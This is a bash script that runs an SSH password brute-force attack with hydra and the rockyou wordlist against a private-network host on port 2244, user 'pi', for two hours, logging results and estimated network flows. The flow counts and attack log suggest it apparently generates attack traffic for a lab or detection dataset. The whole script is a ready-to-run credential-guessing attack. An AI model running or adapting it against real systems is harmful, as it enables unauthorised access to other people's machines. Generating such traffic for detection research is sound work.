#!/bin/bash
TARGET="192.168.1.215"
PORT=2244
DURATION=7200  # 2 hours
WORDLIST="/usr/share/wordlists/rockyou.txt"
LOG_FILE="logs/attack_02_ssh_port2244_$(date +%Y%m%d_%H%M%S).log"

echo "=========================================" | tee $LOG_FILE
echo "Attack 2: SSH Brute Force - Port 2244" | tee -a $LOG_FILE
echo "VM IP: $(hostname -I | awk '{print $1}')" | tee -a $LOG_FILE
echo "Target: $TARGET:$PORT" | tee -a $LOG_FILE
echo "Start: $(date)" | tee -a $LOG_FILE
echo "Duration: 2 hours" | tee -a $LOG_FILE
echo "Wordlist: RockyYou (14M passwords)" | tee -a $LOG_FILE
echo "Settings: 8 threads, 10s delay" | tee -a $LOG_FILE
echo "Expected: ~10,000 SSH flows" | tee -a $LOG_FILE
echo "=========================================" | tee -a $LOG_FILE

if [ ! -f "$WORDLIST" ]; then
    echo "ERROR: RockyYou not found at $WORDLIST" | tee -a $LOG_FILE
    exit 1
fi

START=$(date +%s)

# 8 threads, 10 second delay = ~0.8 attempts/sec
# 2 hours = 7200 sec × 0.8 = 5,760 attempts × 2 flows = ~11,520 flows
timeout $DURATION hydra \
    -l pi \
    -P $WORDLIST \
    -s $PORT \
    -t 8 \
    -w 10 \
    -v \
    ssh://$TARGET \
    2>&1 | tee -a $LOG_FILE

END=$(date +%s)
ACTUAL=$((END - START))

echo "$(date '+%Y-%m-%d %H:%M:%S'),ssh_brute_force,$TARGET,$PORT,$ACTUAL,completed" >> logs/attack_log.csv
echo "Complete: $(date) - Duration: $ACTUAL sec" | tee -a $LOG_FILE
